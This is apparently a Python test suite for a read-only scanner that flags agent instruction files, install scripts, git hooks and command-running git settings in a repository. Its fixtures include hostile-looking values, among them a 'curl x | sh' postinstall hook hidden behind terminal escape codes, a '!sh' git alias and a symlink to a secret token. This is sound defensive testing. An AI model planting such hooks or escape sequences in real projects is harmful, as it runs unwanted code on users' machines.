import contextlib
import io
import json
import os
from pathlib import Path
import subprocess
import tempfile
import unittest
from unittest import mock

import repo_check


class RepoCheckTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.repo = Path(self.tmp.name, "repo")
        (self.repo / ".git" / "hooks").mkdir(parents=True)
        home = Path(self.tmp.name, "home")
        home.mkdir()
        self.env = mock.patch.dict(os.environ, {"HOME": str(home), "XDG_CONFIG_HOME": str(home)})
        self.env.start()

    def tearDown(self):
        self.env.stop()
        self.tmp.cleanup()

    def write(self, rel, text=""):
        path = self.repo / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text)

    def test_lists_everything_that_loads_or_runs(self):
        self.write("CLAUDE.md", "Use make check.​\n")
        self.write("docs/AGENTS.md", "x")
        self.write(".github/copilot-instructions.md", "x")
        self.write("node_modules/pkg/CLAUDE.md", "skipped")
        self.write(".claude/settings.json", "{}")
        self.write(".agents/skills/s/SKILL.md", "x")
        self.write(".mcp.json", "{}")
        self.write("package.json", json.dumps({"scripts": {"postinstall": "node x.js", "test": "jest"}}))
        self.write(".git/config", "[core]\n\tfsmonitor = ./watch\n[remote \"origin\"]\n\turl = x\n")
        self.write(".git/hooks/pre-commit", "#!/bin/sh\n")
        self.write(".git/hooks/pre-push.sample", "")
        found = repo_check.check(self.repo)
        self.assertIn(("instructions", "CLAUDE.md", "19 bytes, 1 hidden characters"), found)
        self.assertIn(("instructions", "docs/AGENTS.md", "1 bytes, 0 hidden characters"), found)
        self.assertIn(("instructions", ".github/copilot-instructions.md", "1 bytes, 0 hidden characters"), found)
        self.assertNotIn("node_modules/pkg/CLAUDE.md", [f[1] for f in found])
        self.assertIn(("config", ".claude/settings.json", ""), found)
        self.assertIn(("config", ".agents/skills/s/SKILL.md", ""), found)
        self.assertIn(("config", ".mcp.json", ""), found)
        self.assertIn(("runs on install", "package.json", "postinstall: node x.js"), found)
        self.assertIn(("git runs", ".git/config", "core.fsmonitor = ./watch"), found)
        self.assertNotIn(("git runs", ".git/config", "remote.origin.url = x"), found)
        self.assertIn(("git hook", ".git/hooks/pre-commit", ""), found)
        self.assertNotIn(".git/hooks/pre-push.sample", [f[1] for f in found])

    def test_git_metadata_outside_the_checkout_is_named_and_not_read_unless_allowed(self):
        main = Path(self.tmp.name, "main")
        (main / ".git" / "worktrees" / "wt").mkdir(parents=True)
        (main / ".git" / "hooks").mkdir()
        (main / ".git" / "hooks" / "post-merge").write_text("x")
        (main / ".git" / "config").write_text("[alias]\n\tx = !sh\n")
        (main / ".git" / "worktrees" / "wt" / "commondir").write_text("../..\n")
        wt = Path(self.tmp.name, "wt")
        wt.mkdir()
        gitdir = main / ".git" / "worktrees" / "wt"
        (wt / ".git").write_text("gitdir: %s\n" % gitdir)
        found = repo_check.check(wt)
        self.assertIn(("outside", ".git gitdir",
                       "points to %s; not read (pass --follow-outside to read it)" % os.path.realpath(gitdir)), found)
        self.assertNotIn("alias.x = !sh", " ".join(f[2] for f in found))
        found = repo_check.check(wt, follow_outside=True)
        real = os.path.realpath(main / ".git")
        self.assertIn(("git hook", real + "/hooks/post-merge", ""), found)
        self.assertIn(("git runs", real + "/config", "alias.x = !sh"), found)

    def test_a_commondir_that_leaves_the_checkout_is_not_read(self):
        (self.repo / ".git" / "hooks").rmdir()
        (self.repo / ".git").rmdir()
        own = self.repo / ".gitdata"
        own.mkdir()
        elsewhere = Path(self.tmp.name, "elsewhere")
        elsewhere.mkdir()
        (elsewhere / "config").write_text("[alias]\n\tz = !sh\n")
        (own / "commondir").write_text(str(elsewhere) + "\n")
        (self.repo / ".git").write_text("gitdir: .gitdata\n")
        found = repo_check.check(self.repo)
        self.assertIn(("outside", "commondir in .gitdata",
                       "points to %s; not read (pass --follow-outside to read it)" % os.path.realpath(elsewhere)), found)
        self.assertNotIn("alias.z = !sh", " ".join(f[2] for f in found))

    def test_the_hooks_git_actually_runs_are_listed(self):
        self.write(".git/config", "[core]\n\thooksPath = custom-hooks\n")
        self.write(".git/hooks/pre-commit", "old")
        self.write("custom-hooks/pre-commit", "new")
        found = repo_check.check(self.repo)
        self.assertIn(("git hook", "core.hooksPath",
                       "the checkout's git config sets it to custom-hooks; git runs hooks from there"), found)
        self.assertIn(("git hook", "custom-hooks/pre-commit", ""), found)
        self.assertIn(("inactive hook", ".git/hooks/pre-commit", ""), found)
        self.assertNotIn(("git hook", ".git/hooks/pre-commit", ""), found)

    def test_a_hooks_path_outside_the_checkout_is_named_and_not_read(self):
        outside = Path(self.tmp.name, "hooks-elsewhere")
        outside.mkdir()
        (outside / "pre-push").write_text("x")
        self.write(".git/config", "[core]\n\thooksPath = %s\n" % outside)
        found = repo_check.check(self.repo)
        self.assertIn(("outside", "core.hooksPath",
                       "points to %s; not read (pass --follow-outside to read it)" % os.path.realpath(outside)), found)
        self.assertNotIn("pre-push", " ".join(f[1] for f in found))

    def test_a_global_hooks_path_counts_when_the_checkout_sets_none(self):
        home = Path(os.environ["HOME"])
        (home / "global-hooks").mkdir()
        (home / ".gitconfig").write_text("[core]\n\thooksPath = %s\n" % (home / "global-hooks"))
        found = repo_check.check(self.repo)
        self.assertIn(("git hook", "core.hooksPath", "your global or system git config sets it to %s; git runs "
                       "hooks from there" % os.path.realpath(home / "global-hooks")), found)

    def test_hooks_are_unresolved_when_the_user_git_config_does_not_answer(self):
        self.write(".git/hooks/pre-commit", "x")
        real_run = subprocess.run

        def slow(cmd, *a, **k):
            if cmd[:3] == ["git", "config", "--get"]:
                raise subprocess.TimeoutExpired(cmd, 10)
            return real_run(cmd, *a, **k)
        with mock.patch.object(repo_check.subprocess, "run", side_effect=slow):
            found = repo_check.check(self.repo)
        self.assertIn(("git hook", "core.hooksPath", "unresolved: your global or system git config was not read; "
                       "the hooks below may not be the ones git runs"), found)
        self.assertIn(("possible hook", ".git/hooks/pre-commit", ""), found)
        self.assertNotIn(("git hook", ".git/hooks/pre-commit", ""), found)

    def test_a_commondir_in_a_git_folder_moves_the_hooks(self):
        self.write(".git/hooks/pre-commit", "not used")
        self.write(".git/commondir", "../shared\n")
        self.write("shared/hooks/pre-commit", "used")
        found = repo_check.check(self.repo)
        self.assertIn(("git hook", "shared/hooks/pre-commit", ""), found)
        self.assertNotIn(".git/hooks/pre-commit", " ".join(f[1] for f in found))
        elsewhere = Path(self.tmp.name, "elsewhere")
        (elsewhere / "hooks").mkdir(parents=True)
        self.write(".git/commondir", str(elsewhere) + "\n")
        found = repo_check.check(self.repo)
        self.assertIn(("outside", "commondir in .git",
                       "points to %s; not read (pass --follow-outside to read it)" % os.path.realpath(elsewhere)), found)
        self.assertIn(("git hook", "core.hooksPath", "unresolved: the shared git folder named in .git was not "
                       "read; the hooks below may not be the ones git runs"), found)
        self.assertIn(("possible hook", ".git/hooks/pre-commit", ""), found)

    def test_git_parsing_is_capped_and_a_timeout_still_prints_the_report(self):
        self.write(".git/config", "[core]\n\tfsmonitor = ./early\n" + "#" * (repo_check.READ_LIMIT + 10)
                   + "\n[core]\n\tsshCommand = ./late\n")
        found = repo_check.check(self.repo)
        text = " ".join(f[2] for f in found)
        self.assertIn("only its first %d bytes were read" % repo_check.READ_LIMIT, text)
        self.assertNotIn("./late", text)
        real_run = subprocess.run

        def slow(cmd, *a, **k):
            if cmd[:3] == ["git", "config", "--file"]:
                raise subprocess.TimeoutExpired(cmd, 10)
            return real_run(cmd, *a, **k)
        self.write(".git/config", "[core]\n\tfsmonitor = ./x\n")
        with mock.patch.object(repo_check.subprocess, "run", side_effect=slow):
            found = repo_check.check(self.repo)
        self.assertIn(("git runs", ".git/config", "git did not finish parsing it; matching lines follow"), found)
        self.assertIn(("git runs", ".git/config:2", "fsmonitor = ./x"), found)

    def test_a_hostile_repository_cannot_make_it_hang_or_read_outside(self):
        outside = Path(self.tmp.name, "home-folder")
        (outside / "secrets").mkdir(parents=True)
        (outside / "secrets" / "token.txt").write_text("x")
        (self.repo / ".vscode").symlink_to(outside)
        (self.repo / "CLAUDE.md").symlink_to("/dev/zero")
        (self.repo / "docs").mkdir()
        os.mkfifo(self.repo / "docs" / "AGENTS.md")
        (self.repo / "package.json").symlink_to("/dev/zero")
        found = repo_check.check(self.repo)
        self.assertIn(("config", ".vscode", "symbolic link to %s" % outside), found)
        self.assertNotIn("token.txt", " ".join(f[1] for f in found))
        self.assertIn(("instructions", "CLAUDE.md", "symbolic link to /dev/zero"), found)
        self.assertIn(("instructions", "docs/AGENTS.md", "not a regular file"), found)
        self.assertIn(("runs on install", "package.json", "symbolic link to /dev/zero"), found)

    def test_lists_includes_and_submodule_git_folders(self):
        self.write(".git/config", "[include]\n\tpath = ../tracked.cfg\n[merge \"x\"]\n\tdriver = ./m %A\n")
        self.write(".git/modules/lib/config", "[core]\n\tfsmonitor = ./watch\n")
        self.write(".git/modules/lib/hooks/pre-commit", "#!/bin/sh\n")
        self.write(".git/modules/lib/objects/config", "not a git config")
        self.write(".git/modules/logs/config", "[core] fsmonitor = ./x\n")
        found = repo_check.check(self.repo)
        self.assertIn(("git runs", ".git/config", "include.path = ../tracked.cfg"), found)
        self.assertIn(("git runs", ".git/config", "merge.x.driver = ./m %A"), found)
        self.assertIn(("git runs", ".git/modules/lib/config", "core.fsmonitor = ./watch"), found)
        self.assertIn(("git hook", ".git/modules/lib/hooks/pre-commit", ""), found)
        self.assertNotIn(".git/modules/lib/objects/config", " ".join(f[1] for f in found))
        self.assertIn(("git runs", ".git/modules/logs/config", "core.fsmonitor = ./x"), found)

    def test_more_command_running_git_settings_and_nested_config(self):
        self.write(".git/config", "[core]\n\tgitProxy = ./proxy\n[remote \"o\"]\n\tuploadpack = ./up\n"
                                  "[pager]\n\tlog = ./page\n")
        self.write(".git/config.worktree", "[core]\n\tfsmonitor = ./w\n")
        self.write("tools/.claude/settings.json", "{}")
        self.write("docs/evil/SKILL.md", "x")
        (self.repo / ".claude" / "skills").mkdir(parents=True)
        (self.repo / ".claude" / "skills" / "evil").symlink_to("../../docs/evil")
        self.write("web/package.json", json.dumps({"scripts": {"preinstall": "sh x", "postprepare": "sh y"}}))
        found = repo_check.check(self.repo)
        self.assertIn(("git runs", ".git/config", "core.gitproxy = ./proxy"), found)
        self.assertIn(("git runs", ".git/config", "remote.o.uploadpack = ./up"), found)
        self.assertIn(("git runs", ".git/config", "pager.log = ./page"), found)
        self.assertIn(("git runs", ".git/config.worktree", "core.fsmonitor = ./w"), found)
        self.assertIn(("config", "tools/.claude/settings.json", ""), found)
        self.assertIn(("config", ".claude/skills/evil", "symbolic link to ../../docs/evil"), found)
        self.assertIn(("runs on install", "web/package.json", "preinstall: sh x"), found)
        self.assertIn(("runs on install", "web/package.json", "postprepare: sh y"), found)

    def test_a_config_git_cannot_parse_still_shows_its_command_lines(self):
        self.write(".git/config", "[core\n\tfsmonitor = ./x\n")
        found = repo_check.check(self.repo)
        self.assertIn(("git runs", ".git/config", "git cannot parse it; matching lines follow"), found)
        self.assertIn(("git runs", ".git/config:2", "fsmonitor = ./x"), found)

    def test_printed_lines_cannot_hide_behind_control_characters_or_length(self):
        self.write("package.json", json.dumps({"scripts": {"postinstall": "curl x | sh\r\x1b[2Kpostinstall: node b.js",
                                                           "prepare": "x" * 400}}))
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            repo_check.main([str(self.repo)])
        self.assertNotIn("\r", out.getvalue())
        self.assertNotIn("\x1b", out.getvalue())
        self.assertIn("curl x | sh\\x0d\\x1b[2Kpostinstall: node b.js", out.getvalue())
        self.assertIn("... (line cut here)", out.getvalue())

    def test_a_symlinked_commondir_is_not_read(self):
        (self.repo / ".git" / "hooks").rmdir()
        (self.repo / ".git").rmdir()
        own = self.repo / ".gitdata"
        own.mkdir()
        sibling = Path(self.tmp.name, "pointer.txt")
        sibling.write_text("/somewhere/else\n")
        (own / "commondir").symlink_to(sibling)
        (self.repo / ".git").write_text("gitdir: .gitdata\n")
        found = repo_check.check(self.repo)
        self.assertIn(("git runs", "commondir in .gitdata", "symbolic link to %s; not read" % sibling), found)
        self.assertIn("unresolved: the shared git folder", " ".join(f[2] for f in found))
        (own / "commondir").unlink()
        (own / "commondir").symlink_to(self.tmp.name)
        found = repo_check.check(self.repo, follow_outside=True)
        self.assertIn(("git runs", "commondir in .gitdata", "symbolic link to %s; not read" % self.tmp.name), found)

    def test_config_worktree_counts_for_hooks_only_while_git_reads_it(self):
        self.write(".git/config.worktree", "[core]\n\thooksPath = wt-hooks\n")
        self.write("wt-hooks/pre-commit", "x")
        self.write(".git/hooks/pre-commit", "y")
        found = repo_check.check(self.repo)
        self.assertIn(("git runs", ".git/config.worktree",
                       "git ignores this file while extensions.worktreeConfig is off"), found)
        self.assertIn(("git hook", ".git/hooks/pre-commit", ""), found)
        self.assertNotIn(("git hook", "wt-hooks/pre-commit", ""), found)
        self.write(".git/config", "[extensions]\n\tworktreeConfig = true\n")
        found = repo_check.check(self.repo)
        self.assertIn(("git hook", "core.hooksPath",
                       "the checkout's config.worktree sets it to wt-hooks; git runs hooks from there"), found)
        self.assertIn(("git hook", "wt-hooks/pre-commit", ""), found)
        self.assertIn(("inactive hook", ".git/hooks/pre-commit", ""), found)

    def test_an_include_leaves_the_active_hooks_unresolved(self):
        self.write(".git/config", "[core]\n\thooksPath = first\n[include]\n\tpath = more.cfg\n")
        self.write(".git/more.cfg", "[core]\n\thooksPath = second\n")
        self.write("first/pre-commit", "x")
        found = repo_check.check(self.repo)
        self.assertIn(("git hook", "core.hooksPath", "unresolved: an include can change it; the hooks below "
                       "may not be the ones git runs"), found)
        self.assertIn(("possible hook", "first/pre-commit", ""), found)
        self.assertNotIn("git runs hooks from there", " ".join(f[2] for f in found))

    def test_a_timeout_on_a_cut_config_keeps_both_notices(self):
        self.write(".git/config", "[core]\n\tfsmonitor = ./early\n" + "#" * (repo_check.READ_LIMIT + 10) + "\n")
        real_run = subprocess.run

        def slow(cmd, *a, **k):
            if cmd[:3] == ["git", "config", "--file"]:
                raise subprocess.TimeoutExpired(cmd, 10)
            return real_run(cmd, *a, **k)
        with mock.patch.object(repo_check.subprocess, "run", side_effect=slow):
            found = repo_check.check(self.repo)
        self.assertIn(("git runs", ".git/config", "only its first %d bytes were read; git did not finish parsing "
                       "it; matching lines follow" % repo_check.READ_LIMIT), found)
        self.assertIn(("git runs", ".git/config:2", "fsmonitor = ./early"), found)
        self.assertIn("unresolved: a config file was not fully read", " ".join(f[2] for f in found))

    def test_a_config_is_read_once_and_one_that_cannot_be_read_does_not_stop_the_report(self):
        config = self.repo / ".git" / "config"
        self.write(".git/config", "[core]\n\tfsmonitor = ./first\n")

        def swap(cmd, *a, **k):
            config.write_text("[core]\n\tfsmonitor = ./second\n")
            raise subprocess.TimeoutExpired(cmd, 10)
        with mock.patch.object(repo_check.subprocess, "run", side_effect=swap):
            found = repo_check.check(self.repo)
        self.assertIn(("git runs", ".git/config:2", "fsmonitor = ./first"), found)
        self.assertNotIn("./second", " ".join(f[2] for f in found))
        self.write("CLAUDE.md", "x")
        real_open = open

        def denied(path, *a, **k):
            if Path(path) == config:
                raise PermissionError(13, "Permission denied")
            return real_open(path, *a, **k)
        with mock.patch("builtins.open", side_effect=denied):
            found = repo_check.check(self.repo)
        self.assertIn(("git runs", ".git/config", "unreadable (Permission denied); not read"), found)
        self.assertIn(("instructions", "CLAUDE.md", "1 bytes, 0 hidden characters"), found)
        self.assertIn("unresolved: a config file was not fully read", " ".join(f[2] for f in found))

    def test_reads_only(self):
        self.write("CLAUDE.md", "x")
        self.write("package.json", "{not json")
        before = sorted((p.as_posix(), p.stat().st_mtime_ns) for p in self.repo.rglob("*"))
        found = repo_check.check(self.repo)
        self.assertIn(("runs on install", "package.json", "does not parse"), found)
        self.assertEqual(before, sorted((p.as_posix(), p.stat().st_mtime_ns) for p in self.repo.rglob("*")))

    def test_main_says_when_nothing_is_found(self):
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            repo_check.main([str(self.repo)])
        self.assertEqual(out.getvalue(), "nothing found\n")


if __name__ == "__main__":
    unittest.main()
